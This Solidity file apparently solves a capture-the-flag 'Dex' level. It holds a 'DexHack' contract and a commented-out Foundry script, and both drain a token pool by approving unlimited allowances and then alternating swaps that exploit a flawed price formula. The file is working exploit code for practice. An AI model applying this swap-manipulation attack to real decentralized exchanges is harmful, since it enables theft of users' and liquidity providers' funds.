// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Dex} from "z_levels/Dex.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

// import {Script} from "forge-std/Script.sol";
// import {console} from "forge-std/console.sol";

// contract DexScript is Script{

//     Dex public dex = Dex(0x73379d8B82Fda494ee59555f333DF7D44483fD58);

//     function run() external{
//         address t1 = dex.token1();
//         address t2 = dex.token2();

//         vm.startBroadcast(vm.envUint("PRIVATE_KEY"));

//         dex.swap(t1,t2,10);
//         dex.swap(t2,t1,20);
//         dex.swap(t1,t2,24);
//         dex.swap(t2,t1,30);
//         dex.swap(t1,t2,40);
//         dex.swap(t2,t1,50);
        
//         vm.stopBroadcast();
//     }
// }


contract DexHack{
    
    Dex public dex;
    
    constructor(address _target){
        dex = Dex(_target);
    }

    function attack() external {

        address token1 = dex.token1();
        address token2 = dex.token2();

        IERC20(token1).approve(address(dex), type(uint).max);
        IERC20(token2).approve(address(dex), type(uint).max);

        dex.swap(token1, token2, 10);
        dex.swap(token2, token1, 20);
        dex.swap(token1, token2, 24);
        dex.swap(token2, token1, 30);
        dex.swap(token1, token2, 41);
        dex.swap(token2, token1, 45);
        

    }

}